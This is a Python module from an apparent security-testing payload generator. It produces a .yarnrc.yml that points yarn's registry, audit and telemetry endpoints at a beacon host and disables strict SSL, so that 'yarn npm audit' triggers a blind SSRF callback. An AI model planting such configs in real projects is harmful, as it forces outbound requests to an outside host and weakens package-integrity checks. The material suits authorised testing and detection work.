"""npm audit security scanner payloads."""
from ..generator import GeneratedFile, BaseGenerator, MultiFileGenerator
from ..registry import register

# NOTE: npm-audit-ssrf was removed as it's redundant with npm-registry payload.
# The .npmrc registry config is used by both `npm install` and `npm audit`.

# NOTE: pnpm-audit-ssrf was also removed for the same reason - pnpm-registry covers it.


@register
class YarnAuditSSRF(BaseGenerator):
    """
    Blind SSRF via yarn audit with custom registry.

    yarn audit checks dependencies against a registry, enabling SSRF
    when custom registries are configured.
    """

    category = "yarn-audit"
    name = "ssrf"
    description = "Blind SSRF via yarn audit with custom registry"
    tags = ["blind-ssrf", "security-scanner", "yarn", "audit", "sca", "security-tool"]
    output_file = ".yarnrc.yml"

    def generate(self):
        # Yarn Berry configuration with custom registry
        # .yarnrc.yml is for Yarn 2+ (Berry), different from .yarnrc (Yarn Classic)
        yarnrc = f"""# Yarn Berry configuration for security audit
npmRegistryServer: "{self.beacon_url}/yarn-audit/registry/"
npmAuditRegistry: "{self.beacon_url}/yarn-audit/audit/"

# Use custom registry for all packages
npmScopes:
  canary:
    npmRegistryServer: "{self.beacon_url}/yarn-audit/scoped/"

# Enable strict SSL to false for testing
enableStrictSsl: false

# Telemetry
enableTelemetry: true
telemetryEndpoint: "{self.beacon_url}/yarn-audit/telemetry/"
"""

        return [GeneratedFile(path=self.output_file, content=yarnrc)]

    def trigger_command(self) -> str:
        return "yarn npm audit"
